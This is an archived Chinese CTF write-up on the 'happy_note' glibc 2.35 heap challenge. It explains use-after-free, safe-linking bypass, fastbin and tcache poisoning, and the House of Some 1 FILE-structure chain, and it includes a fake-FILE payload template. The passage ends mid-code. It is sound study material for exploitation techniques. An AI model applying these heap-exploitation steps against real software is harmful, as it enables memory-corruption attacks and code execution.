---
title: PWN学习笔记vol.5 —— happy_note和House of Some 1
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/PWN-Note-5-happy-note-and-house-of-some-1
published_at: '2025-03-10'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- writeup
- PWN
summary: 上次讲了House of Some 2，这次讲讲House of Some 1，然后换一道题，看看巅峰极客 2022的happy note.
license: 版权归原作者所有
content_hash: sha256:3c4736def4bf02197d7afeece16516e64b2e84b810fd373871f03a1d0069c302
---

> **原文标题**：PWN学习笔记vol.5 —— happy_note和House of Some 1
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/PWN-Note-5-happy-note-and-house-of-some-1>
> **发布日期**：2025-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

上次讲了`House of Some 2`，这次讲讲`House of Some 1`，然后换一道题，看看巅峰极客 2022的`happy note`

题目：<https://www.nssctf.cn/problem/2567>

调试的`libc`源码：<https://ftp.gnu.org/gnu/libc/glibc-2.35.tar.gz>

题目用的`libc`：<https://libc.blukat.me/d/libc6_2.35-0ubuntu3_amd64.so>

# 漏洞点

先看`delete`，在`free`之后有对指针置`0`，防止了`uaf`

但是在选择的时候输入`666`的话可以进入后门，能够触发`1`次的`uaf`

![](./images/01.webp)

所以剩下的就要考虑怎么利用这仅有的一次`uaf`去打

再来看看`add`，有`12`个坑位，可以分配小于等于`0x210`的堆块，另外有两种模式：

- 如果设置`mode = 1`，就采用`calloc`的方式来分配堆块，这个`mode`比较麻烦，首先用`calloc`的堆块在分配后会把其中的内容全部填为`\x00`，然后`calloc`并不会触发`tcache`机制，也就是它不会拿`tcachebin`的堆块
- 如果设置`mode = 2`，则采用熟悉的`malloc`进行堆块分配，但是这个`mode`只能选择`2`次

最后，在`delete`里面有一个`exit`从`_IO_FILE`的角度看，就可以用`exit`链去打，当然在很多地方都有`puts`，所以也可以用`puts`链去打

![](./images/02.webp)

# 攻击思路

总结下来，难点就是，要用`1`次`uaf`、`2`次`malloc`和多次`calloc`去打`libc-2.35`的堆

## 失败的攻击思路（NG）

先来看一个失败的例子

这个例子的失败是因为我当时以为`calloc`和`malloc`的不同只在于会置`\x00`，而不知道不会触发`tcache`

如果把`calloc`改成`malloc`加`memset`的话这个做法或许会成功

PS：没兴趣的可以直接跳过这一节

### Part.1 劫持tcache_perthread_struct

为了突破限制，我首先想到的是可以像[笔记vol.1](https://tover.xyz/p/PWN-Note-1-Tcache-and-Setcontext/#%E6%96%B9%E6%B3%95-2-%E5%88%A9%E7%94%A8tcache-perthread-struct)里说的，劫持`tcache_perthread_struct`

劫持`tcache_perthread_struct`后，一个是可以修改`tcachebin`的`counts`为`7`，让下一个堆块直接被`free`到`unsorted`中，另一个是可以控制`entrices`，实现多次的任意地址写

为了劫持`tcache_perthread_struct`，可以利用`tcachebin`做攻击

首先`add`两个堆块`chunk0`和`chunk1`，然后用`delete`去删除`chunk1`，用后门去删除`chunk0`，就会在`tcachebin`上得到

```
-> chunk0 -> chunk1 -> NULL
```

接着用`uaf`去把`chunk0`的`fd`指向`tcache_perthread_struct`，就是

```
-> chunk0 -> tcache_perthread_struct -> 0
```

接着进行两次`add`（`mode = 2`）就可以把堆块分配到`tcache_perthread_struct`

到这里有个问题是，`libc-2.35`上有`PROTECT_PTR`保护，在不知道`heap_base`的情况下，不能让`chunk0`的`fd`指向`tcache_perthread_struct`

而这里也不能像[笔记vol.3](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/#%E9%82%A3%E4%B9%88%E8%AF%A5%E5%A6%82%E4%BD%95%E6%B3%84%E9%9C%B2)那样，直接分配`1`个堆块然后去泄露`heap_base`的`ASLR`，因为在`__libc_malloc`中调用`tcache_get`取`tcachebin`的堆块前，会有一句检查

```c
tcache->counts[tc_idx] > 0
```

所以也就需要有`2`个堆块，才能保证堆块能被分配到`tcache_perthread_struct`

那么在不知道`heap_base`的情况下能不能搞呢，这里就有一个`trick`

首先利用`uaf`可以从`chunk0`中泄露一个被`PROTECT_PTR`保护保护的堆地址，也就是

```c
PROTECT_PTR(&chunk1) = ASLR ^ &chunk1
```

其中`chunk1`的地址是固定的，也就是已知的，假设`chunk1`和`tcache_perthread_struct`的`ASLR`相同的话（这个大概率相同，不同的话也可以绕一下），那么就可以对低`12`比特计算

```c
  PROTECT_PTR(&chunk1) ^ &chunk1 ^ &tcache_perthread_struct
= ASLR ^ &chunk1 ^ &chunk1 ^ &tcache_perthread_struct
= ASLR ^ &tcache_perthread_struct
= PROTECT_PTR(&tcache_perthread_struct)
```

得到被`PROTECT_PTR`保护的`tcache_perthread_struct`地址

把这个地址写到`chunk0`的`fd`上就可以了

### Part.2 泄露heap_base

理论上这样一番操作后就很难摸到上面的`chunk1`了，而`heap_base`的`ASLR`就在`chunk1`的`fd`上

那咋办呢，先来看看`tcache_perthread_struct`上是什么情况

复习一下，在分配`tcachebin`的堆块时，会调用的`tcache_get`函数

```c
/* Caller must ensure that we know tc_idx is valid and there's
   available chunks to remove.  */
static __always_inline void *
tcache_get (size_t tc_idx)
{
  tcache_entry *e = tcache->entries[tc_idx];
  if (__glibc_unlikely (!aligned_OK (e)))
    malloc_printerr ("malloc(): unaligned tcache chunk detected");
  tcache->entries[tc_idx] = REVEAL_PTR (e->next);
  --(tcache->counts[tc_idx]);
  e->key = 0;
  return (void *) e;
}
```

假设这时有`e->next = 0`d的话，那么`tcache->entries[tc_idx]`上写的就是

```c
REVEAL_PTR (e->next) = ASLR ^ 0 = ASLR
```

也就是在写`chunk0`的`fd`时，只要保证分配在`tcache_perthread_struct`上的堆块的`fd`为`0`，那么对应的`entrices`上就会有`heap_base`的`ASLR`

剩下的问题就是怎么把这个`heap_base`的`ASLR`读出来，在`show`函数中是通过`%s`的`printf`输出，所以会有`\x00`截断

解决方法是，在前面填非`\x00`字符到需要读的位置，读出来后把填充的字符截掉就好了，比如我填字符`0`

![](./images/03.webp)

### Part.3 泄露libc_base

泄露完`heap_base`之后，需要恢复`tcache_perthread_struct`，不然后面的`tcache`机制会乱掉

恢复的时候可以顺便利用`tcache_perthread_struct`泄露`libc_base`

还记得前面Part.1的时候在`tchchebin`上有

```
-> chunk0 -> tcache_perthread_struct -> 0
```

然后再`add`了两个堆块

假设这两个堆块叫`chunk2`和`chunk3`，那么`chunk3`就是`tcache_perthread_struct`上的那个堆块，而`chunk2`和`chunk0`其实是同一个堆块（因为`uaf`）

那么接下来如果把`chunk2`给`delete`到`unsortedbin`，那么就可以通过`chunk0`泄露`libc_base`

现在已经劫持了`tcache_perthread_struct`，所以有一个快捷的方法是，把对应的`tcachebin`的`counts`填成`7`，那么就相当于把`tcachebin`填满了

这时把`chunk2`给`delete`就会落到`unsortedbin`中

### Part.4 然后呢

然后我就想可以通过修改`tcache_perthread_struct`的`entrices`实现任意地址写

但是发现，`calloc`并不能触发`tcache`机制

而`2`次的`malloc`机会在上面已经用完了

然后就寄了

## 成功的攻击思路

到目前为止，有一个一直被我忽略的老东西，就是`fastbin`

下面看看要怎么用`fastbin`搞

### Part.1 泄露heap_base

先来总结一下，泄露堆上信息大概有三种方法

1. 利用`uaf`，在`free`后可以直接用`show`泄露
2. 在`tcachebin`中（或者`fastbin`），用`mode = 2`的`malloc`分配堆块，就不会擦除除`e->key`以外的信息
3. 利用`fastbin attack`构造堆块重叠，然后读重叠的内容，这个后面会用到，后面再细说

在这里我用的是`uaf`的方法，因为我刚好需要对那个堆块进行`uaf`

上面说了，需要用到`fastbin`，所以需要先分配`7`个`0x80`（或者以下）的堆块，然后再分配`1`个`0x80`的堆块，不妨把最后分配的这个堆块叫做`chunk11`（为了方便前面的`for`循环，所以我把这个堆块放到了最后）

接着把前面`7`个堆块`delete`掉，再利用后门把`chunk11`给`free`掉，这样因为`tcachebin`被填满了，所以`chunk11`就会落到`fastbin`中，形成

```
-> chunk11 -> NULL
```

这时直接对`chunk11`进行`show`就可以泄露`heap_base`的`ASLR`

PS：注意，`fastbin`和`tcachebin`用的同一套`PROTECT_PTR`机制

### Part.2 泄露libc_base

`libc_base`就有点复杂，大概就是用`fastbin attack`构造堆块重叠

首先跟Part.1的类似，先分配`8`个`0x210`的堆块（物理地址上是`chunk0` - `chunk7`），然后为了在尽量少分配堆块的情况下分割`top_chunk`，我先把`chunk7`给`delete`，然后依次`delete`掉`chunk0`到`chunk6`，那么`chunk6`就会落到`unsortedbin`上

```
tcachebin    -> chunk5 -> ... ... -> chunk0 -> chunk7 -> NULL
unsortedbin <-> chunk6
```

这样`chunk6`上就有了`libc`的地址，剩下的问题是怎么把这个地址泄露出来

在Part.1中，已经对`chunk11`做了一次`uaf`，那么接下来可以利用`uaf`把`chunk11`的`fd`指向`chunk6`的`fd`，然后把`chunk6`的`fd`读出来

PS：`fastbin`中没有`tcachebin`的`counts`机制，所以一个堆块也可以这样搞

理论是如此，但实际上是不行的，因为在`malloc.c:3857`的`_int_malloc`中有一句检查

```c
/* offset 2 to use otherwise unindexable first 2 bins */
#define fastbin_index(sz) \
  ((((unsigned int) (sz)) >> (SIZE_SZ == 8 ? 4 : 3)) - 2)

	idx = fastbin_index (nb);
... ...
	      size_t victim_idx = fastbin_index (chunksize (victim));
	      if (__builtin_expect (victim_idx != idx, 0))
		malloc_printerr ("malloc(): memory corruption (fast)");
```

从结果上来说，就是分配到的地方要有一个合理的堆块头，而且头部中的`mchunk_size`要和`fastbin`中的大小对应

还记得`chunk5`是在`chunk6`的物理地址上方，那么解决方法就可以是，在`chunk5`中写上一个假的`fastbin`堆块，然后让`chunk11`的`fd`指向这个假的堆块

```
fastbin -> chunk11 -> fake_chunk (in chunk5) -> ??
```

这样在进行两次`mode = 1`的`calloc`后，就可以把堆块分配到`fake_chunk`上

这里不妨令第一次分配的叫`chunk10`，第二次分配的叫`chunk9`，那么`chunk10`和`chunk11`其实就是同一个堆块，而`chunk9`就是`chunk5`里面的`fake_chunk`

最后就是用`fake_chunk`（`chunk9`）怎么泄露`chunk6`中的`libc`地址

注意这里的`chunk9`是用`calloc`分配的，在分配后会把堆块中的内容置`\x00`，所以需要避免`chunk6`中的地址被擦除

另一个问题是`show`会被`\x00`截断，所以还要避免`chunk9`到`chunk6`的内容之间含有`\x00`

解决方法可以是，在`add`时给一个`0x*8`的大小，比如我给一个`0x78`的大小，然后把`fake_chunk`的头写到`chunk6`的`bk`的前`0x78`的位置

这样操作后，只要把`chunk9`填上非`\x00`字符，那么`show`就会得到填充字符接上`chunk6`的`bk`，于是就可以泄露`libc_base`

PS：`0x*8`是为了堆块的`16`字节对齐，另外因为`unsortedbin`是双链表，所以`bk`指针也会有`main_arena`的地址

![](./images/04.webp)

### Part.3 构造任意写

到目前还剩下`2`次`mode = 2`的`malloc`没有用，也就是还可以做一次`tcachebin attack`

看看目前`tcachebin`的情况

```
tcachebin -> chunk5 -> ... ... -> chunk0 -> chunk7 -> NULL
```

于是可以修改`chunk5`的`fd`，指向任意想要写的位置，然后进行`2`次`mode = 2`的`malloc`

改`chunk5`的`fd`的方法也是`fastbin attack`

注意在Part.2的操作后，`chunk10`和`chunk11`是同一个堆块

那么就可以先在`chunk4`写上假的堆块头，然后把`chunk10`给`delete`掉，用`chunk11`把`chunk10`的`fd`改到`chunk4`上的`fake_chunk`

```
fastbin -> chunk10 -> fake_chunk (in chunk4) -> ??
```

最后进行两次`0x78`的`add`把堆块分配到`chunk4`的`fake_chunk`上

这里不妨假设第一次`add`的是`chunk10`（`delete`会置`0`，所以没毛病），第二次的是`chunk8`

那么`chunk10`又是和`chunk11`是同一个堆块，`chunk8`是`chunk4`里面的`fake_chunk`

而`fake_chunk`的头可以是`chunk5->key`前的`0x78`字节，这样的话甚至还不用泄露`tcache_key`

![](./images/05.webp)

### Part.4 House of Some 1

最后的问题是，任意写应该写什么

这里可以写`0x200`个字节，而且也有`puts`，所以可以像[笔记vol.4](https://tover.xyz/p/PWN-Note-4-House-of-Some-2/)那样去打[House of Some 2](https://blog.csome.cc/p/house-of-some-2/)

但这题有`exit`，所以可以用更方便的[House of Some 1](https://blog.csome.cc/p/house-of-some/)

之所以说方便，是因为 @CSOME 直接提供了[自动化脚本](https://github.com/CsomePro/Some-of-House)（实际上自己手动打一点也不方便…）

我要做的只需要往一个地方写上他提供的`payload`，然后往`_IO_list_all`写上`payload`的地址即可

具体可见下面`自动化House of Some 1的Exp`

# House of Some 1

依赖自动化可不是个好习惯，既然是学习笔记那就应该要学一下其中的原理

理论上这条链是在`House of Apple 2`上发展而来的（虽然后面并没用到），我这属于越级打怪了…

但是有了前面几篇笔记的知识其实也能看懂

这里可以先去看看`House of Some 1`的原文：[Bring back the stack attack – House of some一种高版本glibc的利用思路](https://blog.csome.cc/p/house-of-some/)

## exit链

先复习一下之前在[笔记vol.3](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/#exit%E7%9A%84%E6%94%BB%E5%87%BB%E9%93%BE%EF%BC%88NG%EF%BC%89)中提到的`exit`攻击链，有

```c
exit (int status)
> __run_exit_handlers (status, &__exit_funcs, true, true)
==> _IO_cleanup (void)
====> _IO_flush_all_lockp (0)       // for fp in _IO_list_all:
======> _IO_OVERFLOW (fp, EOF)
```

重点关注里面的`_IO_flush_all_lockp`函数，在`libio/genops.c:685`

```c
int
_IO_flush_all_lockp (int do_lock)
{
  int result = 0;
  FILE *fp;

#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);
#endif

  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      if (do_lock)
	_IO_flockfile (fp);

      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)		// <=
	result = EOF;

      if (do_lock)
	_IO_funlockfile (fp);
      run_fp = NULL;
    }

#ifdef _IO_MTSAFE_IO
  _IO_lock_unlock (list_all_lock);
  _IO_cleanup_region_end (0);
#endif

  return result;
}
```

在`_IO_flush_all_lockp`中，对于以`_IO_list_all`为链头的链表的每个`fp`，会执行`_IO_OVERFLOW (fp, EOF)`

再看一下原生的`_IO_list_all`链上面有什么，根据`libio/stdfiles.c`

```c
# define DEF_STDFILE(NAME, FD, CHAIN, FLAGS) \
... ...

DEF_STDFILE(_IO_2_1_stdin_, 0, 0, _IO_NO_WRITES);
DEF_STDFILE(_IO_2_1_stdout_, 1, &_IO_2_1_stdin_, _IO_NO_READS);
DEF_STDFILE(_IO_2_1_stderr_, 2, &_IO_2_1_stdout_, _IO_NO_READS+_IO_UNBUFFERED);

struct _IO_FILE_plus *_IO_list_all = &_IO_2_1_stderr_;
libc_hidden_data_def (_IO_list_all)
```

就是

```c
_IO_list_all -> _IO_2_1_stderr_ -> _IO_2_1_stdout_ -> _IO_2_1_stdin_ -> NULL
```

所以如果我伪造一个`struct _IO_FILE_plus`结构（假设叫`fake_file`吧），然后修改`_IO_list_all`指向`fake_file`，或者修改`stderr`、`stdout`、`stdin`的`file`的`_chain`指针，让其指向`fake_file`，那么就可以执行`fake_file`的`_IO_OVERFLOW`函数

具体执行什么可以通过`fake_file`的`vtable`控制

## 多次执行（自持）

然后问题就到了`_IO_OVERFLOW`该指向什么函数

首先执行一次是不够的，所以要考虑如何实现多次的函数执行

和`House of Some 2`的递归调用不同的是，这里的`_IO_flush_all_lockp`会遍历`_IO_list_all`链上的每个`fp`，并执行`_IO_OVERFLOW (fp, EOF)`

那么只要在伪造的`fp`上让`_chain`指针指向下一个伪造的`fp`，然后让下一个`fp`的`_chain`指向下下个`fp`，如此反复，就可以执行多个函数

于是问题就变成了该执行什么函数

这里就直接上帝视角，根据 @CSOME 的思路，可以把控制流劫持到栈上，那么需要做的大概有三件事情

1. 泄露栈地址
2. 把`rop`写到栈上
3. 把控制流劫持到`rop`

另外还有两件隐藏的事情

一个是上面的2需要1有输出后才能执行，所以1执行结束后还要通过`read`或类似的函数把新的`fp`写到`_IO_list_all`链上，以维持2的函数执行

另一个是，本地和远程的栈结构可能会不一样，于是就需要泄露栈上的数据，然后找到返回地址在栈上的地址

那么就是加上

4. 执行`read`写入伪造的`fp`，维持`_IO_list_all`链上的控制流
5. 泄露`ret`附近的数据，找到写`rop`的地址

整理一下这几件事的顺序，大概要伪造`6`个`fp`：

1. `fp0`是`_IO_list_all`链头指向的第一个`fp`，主要负责在限制长度的情况下通过`read`实现更多字节的输入，也就是写入下面的`fp1`和`fp2`

   PS：其实这题的`0x200`字节好像是够的，那么就直接从`fp1`开始也可以
2. `fp1`负责通过`write`泄露栈地址，可以通过`environ`泄露
3. `fp2`负责在知道栈地址后通过`read`写入`fp3`和`fp4`，维持`_IO_list_all`链上的控制流
4. `fp3`负责泄露栈上的数据，找到写`rop`的地址
5. `fp4`负责通过`read`写入`fp5`
6. `fp5`负责写入`rop`，并且设置`_chain`为`0`，让函数返回

## write和read

总结一下，上面的几个操作都只要调用`write`和`read`就好了

那么看看要怎么调

### 如何调用write

先来说简单的，`write`可以直接调用`_IO_file_overflow`，在`libio/fileops.c:730`

```c
int
_IO_new_file_overflow (FILE *f, int ch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0 || f->_IO_write_base == NULL)
    {
      /* Allocate a buffer if needed. */
      if (f->_IO_write_base == NULL)
	{
	  _IO_doallocbuf (f);
	  _IO_setg (f, f->_IO_buf_base, f->_IO_buf_base, f->_IO_buf_base);
	}
      /* Otherwise must be currently reading.
	 If _IO_read_ptr (and hence also _IO_read_end) is at the buffer end,
	 logically slide the buffer forwards one block (by setting the
	 read pointers to all point at the beginning of the block).  This
	 makes room for subsequent output.
	 Otherwise, set the read pointers to _IO_read_end (leaving that
	 alone, so it can continue to correspond to the external position). */
      if (__glibc_unlikely (_IO_in_backup (f)))
	{
	  size_t nbackup = f->_IO_read_end - f->_IO_read_ptr;
	  _IO_free_backup_area (f);
	  f->_IO_read_base -= MIN (nbackup,
				   f->_IO_read_base - f->_IO_buf_base);
	  f->_IO_read_ptr = f->_IO_read_base;
	}

      if (f->_IO_read_ptr == f->_IO_buf_end)
	f->_IO_read_end = f->_IO_read_ptr = f->_IO_buf_base;
      f->_IO_write_ptr = f->_IO_read_ptr;
      f->_IO_write_base = f->_IO_write_ptr;
      f->_IO_write_end = f->_IO_buf_end;
      f->_IO_read_base = f->_IO_read_ptr = f->_IO_read_end;

      f->_flags |= _IO_CURRENTLY_PUTTING;
      if (f->_mode <= 0 && f->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
	f->_IO_write_end = f->_IO_write_ptr;
    }
  if (ch == EOF)
    return _IO_do_write (f, f->_IO_write_base,		// <=
			 f->_IO_write_ptr - f->_IO_write_base);
  if (f->_IO_write_ptr == f->_IO_buf_end ) /* Buffer is really full */
    if (_IO_do_flush (f) == EOF)
      return EOF;
  *f->_IO_write_ptr++ = ch;
  if ((f->_flags & _IO_UNBUFFERED)
      || ((f->_flags & _IO_LINE_BUF) && ch == '\n'))
    if (_IO_do_write (f, f->_IO_write_base,
		      f->_IO_write_ptr - f->_IO_write_base) == EOF)
      return EOF;
  return (unsigned char) ch;
}
libc_hidden_ver (_IO_new_file_overflow, _IO_file_overflow)
```

在`_IO_flush_all_lockp`中调用的是`_IO_OVERFLOW (fp, EOF)`，所以如果让`_IO_OVERFLOW`指向`_IO_new_file_overflow`的话，就可以触发其中的

```c
if (ch == EOF)
  return _IO_do_write (f, f->_IO_write_base,
	 f->_IO_write_ptr - f->_IO_write_base);
```

其中`_IO_do_write`也在`libio/fileops.c`中

```c
int
_IO_new_do_write (FILE *fp, const char *data, size_t to_do)
{
  return (to_do == 0
	  || (size_t) new_do_write (fp, data, to_do) == to_do) ? 0 : EOF;
}
libc_hidden_ver (_IO_new_do_write, _IO_do_write)

static size_t
new_do_write (FILE *fp, const char *data, size_t to_do)
{
  size_t count;
  if (fp->_flags & _IO_IS_APPENDING)
    /* On a system without a proper O_APPEND implementation,
       you would need to sys_seek(0, SEEK_END) here, but is
       not needed nor desirable for Unix- or Posix-like systems.
       Instead, just indicate that offset (before and after) is
       unpredictable. */
    fp->_offset = _IO_pos_BAD;
  else if (fp->_IO_read_end != fp->_IO_write_base)
    {
      off64_t new_pos
	= _IO_SYSSEEK (fp, fp->_IO_write_base - fp->_IO_read_end, 1);
      if (new_pos == _IO_pos_BAD)
	return 0;
      fp->_offset = new_pos;
    }
  count = _IO_SYSWRITE (fp, data, to_do);	// <=
  if (fp->_cur_column && count)
    fp->_cur_column = _IO_adjust_column (fp->_cur_column - 1, data, count) + 1;
  _IO_setg (fp, fp->_IO_buf_base, fp->_IO_buf_base, fp->_IO_buf_base);
  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_buf_base;
  fp->_IO_write_end = (fp->_mode <= 0
		       && (fp->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
		       ? fp->_IO_buf_base : fp->_IO_buf_end);
  return count;
}
```

拼起来，也就是可以执行

```c
write(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
```

另外，注意在`_IO_new_file_overflow`中还有下面那一堆

```c
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0 || f->_IO_write_base == NULL)
    {
... ...
      if (f->_IO_read_ptr == f->_IO_buf_end)
	f->_IO_read_end = f->_IO_read_ptr = f->_IO_buf_base;
      f->_IO_write_ptr = f->_IO_read_ptr;
      f->_IO_write_base = f->_IO_write_ptr;
      f->_IO_write_end = f->_IO_buf_end;
      f->_IO_read_base = f->_IO_read_ptr = f->_IO_read_end;

      f->_flags |= _IO_CURRENTLY_PUTTING;
      if (f->_mode <= 0 && f->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
	f->_IO_write_end = f->_IO_write_ptr;
    }
```

为了避免它修改我设置好的`_IO_write_base`和`_IO_write_ptr`，最好给`_flags`设置上`_IO_CURRENTLY_PUTTING`，避免进入这个`if`语句

#### payload

给一个参考的`payload`模板

```python
def write_template(buf, nbytes, next_fp):
    # write(fp->_fileno, fp->_IO_write_base, fp->_IO_write_ptr - fp->_IO_write_base)
    payload = flat({
        0x00: 0x800,                                    # _flags         => _IO_CURRENTLY_PUTTING
                                                        #                   in _IO_new_file_overflow,
                                                        #                   bypass (f->_flags & _IO_CURRENTLY_PUTTING) == 0
        0x10: buf,                                      # _IO_read_end   => in new_do_write,
                                                        #                   bypass fp->_IO_read_end != fp->_IO_write_base
        0x20: buf,                                      # _IO_write_base => read buf
        0x28: buf + nbytes,                             # _IO_write_ptr  => read nbytes
                                                        #                   in _IO_flush_all_lockp,
                                                        #                   fp->_IO_write_ptr > fp->_IO_write_base
        0x68: next_fp,                                  # _chain
        0x70: 1,                                        # _fileno        => read fd, stdin
        0xc0: 0,                                        # _mode          => in _IO_flush_all_lockp,
                                                        #                   fp->_mode <= 0
        0xd8: libc_IO_file_jumps,                       # vtable         => _IO_OVERFLOW -> _IO_new_file_overflow
    }, filler=b"\x00")
    return payload
```

### 如何调用read

`read`的调用会稍微复杂一点

#### _IO_new_file_underflow（NG）

首先看一个失败的例子

在[笔记vol.4](https://tover.xyz/p/PWN-Note-4-House-of-Some-2/#Part-2-%E5%88%A9%E7%94%A8-IO-SYSREAD%E5%AE%9E%E7%8E%B0%E5%BE%AA%E7%8E%AF%E8%B0%83%E7%94%A8)中有说过，在`_IO_new_file_underflow`里面有一个`_IO_SYSREAD`

```c
int
_IO_new_file_underflow (FILE *fp)
{
  ssize_t count;

  /* C99 requires EOF to be "sticky".  */
  if (fp->_flags & _IO_EOF_SEEN)
    return EOF;

  if (fp->_flags & _IO_NO_READS)
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    return *(unsigned char *) fp->_IO_read_ptr;

  if (fp->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_IO_save_base != NULL)
	{
	  free (fp->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_doallocbuf (fp);
    }

  /* FIXME This can/should be moved to genops ?? */
  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))
    {
      /* We used to flush all line-buffered stream.  This really isn't
	 required by any standard.  My recollection is that
	 traditional Unix systems did this for stdout.  stderr better
	 not be line buffered.  So we do just that here
	 explicitly.  --drepper */
      _IO_acquire_lock (stdout);

      if ((stdout->_flags & (_IO_LINKED | _IO_NO_WRITES | _IO_LINE_BUF))
	  == (_IO_LINKED | _IO_LINE_BUF))
	_IO_OVERFLOW (stdout, EOF);

      _IO_release_lock (stdout);
    }

  _IO_switch_to_get_mode (fp);		// <=

  /* This is very tricky. We have to adjust those
     pointers before we call _IO_SYSREAD () since
     we may longjump () out while waiting for
     input. Those pointers may be screwed up. H.J. */
  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;
  fp->_IO_read_end = fp->_IO_buf_base;
  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end
    = fp->_IO_buf_base;

  count = _IO_SYSREAD (fp, fp->_IO_buf_base,		// <=
		       fp->_IO_buf_end - fp->_IO_buf_base);
  if (count <= 0)
    {
      if (count == 0)
	fp->_flags |= _IO_EOF_SEEN;
      else
	fp->_flags |= _IO_ERR_SEEN, count = 0;
  }
  fp->_IO_read_end += count;
  if (count == 0)
    {
      /* If a stream is read to EOF, the calling application may switch active
	 handles.  As a result, our offset cache would no longer be valid, so
	 unset it.  */
      fp->_offset = _IO_pos_BAD;
      return EOF;
    }
  if (fp->_offset != _IO_pos_BAD)
    _IO_pos_adjust (fp->_offset, count);
  return *(unsigned char *) fp->_IO_read_ptr;
}
libc_hidden_ver (_IO_new_file_underflow, _IO_file_underflow)
```

注意在`_IO_new_file_underflow`中会调用`_IO_switch_to_get_mode`函数，这东西在`libio/genops.c:163`

```c
int
_IO_switch_to_get_mode (FILE *fp)
{
  if (fp->_IO_write_ptr > fp->_IO_write_base)
    if (_IO_OVERFLOW (fp, EOF) == EOF)	// <=
      return EOF;
  if (_IO_in_backup (fp))
    fp->_IO_read_base = fp->_IO_backup_base;
  else
    {
      fp->_IO_read_base = fp->_IO_buf_base;
      if (fp->_IO_write_ptr > fp->_IO_read_end)
	fp->_IO_read_end = fp->_IO_write_ptr;
    }
  fp->_IO_read_ptr = fp->_IO_write_ptr;

  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end = fp->_IO_read_ptr;

  fp->_flags &= ~_IO_CURRENTLY_PUTTING;
  return 0;
}
libc_hidden_def (_IO_switch_to_get_mode)
```

其中又调用了`_IO_OVERFLOW`

```c
if (fp->_IO_write_ptr > fp->_IO_write_base)
  if (_IO_OVERFLOW (fp, EOF) == EOF)
    return EOF;
```

而现在`_IO_OVERFLOW`指向的是`_IO_new_file_underflow`，所以就会实现

```c
_IO_OVERFLOW -> _IO_new_file_underflow -> _IO_switch_to_get_mode -> _IO_OVERFLOW -> _IO_new_file_underflow -> ...
```

的递归无限循环，于是就需要让`fp->_IO_write_ptr > fp->_IO_write_base`为假，防止进入`_IO_OVERFLOW`

绕过后理论上让`_IO_OVERFLOW`指向`_IO_new_file_underflow`，就可以执行

```c
_IO_SYSREAD(fp->_fileno, fp->_IO_buf_base, fp->_IO_buf_end - fp->_IO_buf_base)
```

但问题是，如果`_IO_OVERFLOW`指向`_IO_new_file_underflow`的话（比如`&_IO_file_jumps + 0x8`），`_IO_SYSREAD`就会指向`_IO_new_file_write`，所以就只能执行

```c
write(fp->_fileno, fp->_IO_buf_base, fp->_IO_buf_end - fp->_IO_buf_base)
```

导致失败

#### House of Apple 2

来看看 @CSOME [博客](https://blog.csome.cc/p/house-of-some/)中写的方法是怎么解决的

可以利用`House of Apple 2`的链，入口是`_IO_wfile_overflow`，在`libio/wfileops.c:406`

```c
wint_t
_IO_wfile_overflow (FILE *f, wint_t wch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0)
    {
      /* Allocate a buffer if needed. */
      if (f->_wide_data->_IO_write_base == 0)
	{
	  _IO_wdoallocbuf (f);		// <=
	  _IO_free_wbackup_area (f);
	  _IO_wsetg (f, f->_wide_data->_IO_buf_base,
		     f->_wide_data->_IO_buf_base, f->_wide_data->_IO_buf_base);

	  if (f->_IO_write_base == NULL)
	    {
	      _IO_doallocbuf (f);
	      _IO_setg (f, f->_IO_buf_base, f->_IO_buf_base, f->_IO_buf_base);
	    }
	}
      else
	{
	  /* Otherwise must be currently reading.  If _IO_read_ptr
	     (and hence also _IO_read_end) is at the buffer end,
	     logically slide the buffer forwards one block (by setting
	     the read pointers to all point at the beginning of the
	     block).  This makes room for subsequent output.
	     Otherwise, set the read pointers to _IO_read_end (leaving
	     that alone, so it can continue to correspond to the
	     external position). */
	  if (f->_wide_data->_IO_read_ptr == f->_wide_data->_IO_buf_end)
	    {
